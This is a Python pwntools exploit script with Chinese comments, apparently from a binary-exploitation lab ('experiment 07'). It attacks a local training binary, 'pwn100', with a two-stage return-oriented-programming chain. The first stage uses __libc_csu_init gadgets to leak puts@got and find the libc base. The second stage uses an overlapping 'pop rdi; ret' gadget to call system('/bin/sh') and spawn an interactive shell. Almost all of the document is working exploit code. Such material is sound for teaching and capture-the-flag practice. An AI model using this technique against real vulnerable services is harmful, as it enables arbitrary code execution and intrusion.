#!/usr/bin/env python3
"""实验 07（中级）ret2csu 对照方案: 用 __libc_csu_init 泄露 + 重叠 gadget 收尾。

为什么这是个对照方案:
  __libc_csu_init 的 epilogue 是
      40075c: 41 5c   pop r12
      40075e: 41 5d   pop r13
      400760: 41 5e   pop r14
      400762: 41 5f   pop r15
      400764: c3      ret
  从 0x400763 开始看, 字节 5f c3 = "pop rdi ; ret" —— 这是指令重叠产生的
  意外 gadget, 因此本机实际上"意外地"存在 pop rdi。

  于是可以只用两阶段:
    stage1: csu 调用 puts(puts@got) 泄露 libc, 返回 main
    stage2: pop rdi = libc 里的 "/bin/sh", 再 system

对照点: stage4 的 csu 路线受 "edi = r15d 只能传 32 位地址" 的限制, 不能用
libc 里的 "/bin/sh"; 而重叠的 pop rdi 直接传 64 位地址, 反而更省事。
两个脚本都能拿到 shell, 记录里对比二者的取舍。

运行方式: python3 exp7_alt.py
"""

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BINARY = './pwn100'
LIBC = '/lib/x86_64-linux-gnu/libc.so.6'

OFFSET = 72
IO_LIMIT = 200

POP_CSU = 0x40075a
CALL_CSU = 0x400740
POP_RDI = 0x400763      # 重叠 gadget: pop rdi ; ret
RET = 0x400764

PUTS_GOT = 0x601018
MAIN = 0x4006b8

libc = ELF(LIBC, checksec=False)


def csu_call(r12, r13, r14, r15, tail=b''):
    block = p64(POP_CSU) + p64(0) + p64(1) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    block += p64(CALL_CSU) + b'\x00' * 8 * 7 + tail
    return block


def exploit(p):
    # stage1: csu 泄露 puts@got
    payload = b'A' * OFFSET + csu_call(PUTS_GOT, 0, 0, PUTS_GOT, tail=p64(MAIN))
    payload = payload.ljust(IO_LIMIT, b'B')
    p.send(payload)
    p.recvuntil(b'bye~\n')
    raw = p.recv(6)          # 6 字节地址, 避免地址含 0x0a 时 recvline 截断
    p.recv(1)                # puts 追加的换行
    puts_addr = u64(raw.ljust(8, b'\x00'))
    base = puts_addr - libc.symbols['puts']
    system = base + libc.symbols['system']
    binsh = base + next(libc.search(b'/bin/sh\x00'))
    log.info(f'leaked puts = {puts_addr:#x}, base = {base:#x}')
    log.info(f'system = {system:#x}, "/bin/sh" = {binsh:#x}')

    # stage2: pop rdi = libc "/bin/sh"; ret 对齐; system
    payload = b'A' * OFFSET
    payload += p64(POP_RDI) + p64(binsh)
    payload += p64(RET)
    payload += p64(system) + p64(0xdeadbeef)
    payload = payload.ljust(IO_LIMIT, b'B')
    p.send(payload)
    return base


def main():
    p = process(BINARY)
    exploit(p)
    p.interactive()


if __name__ == '__main__':
    main()
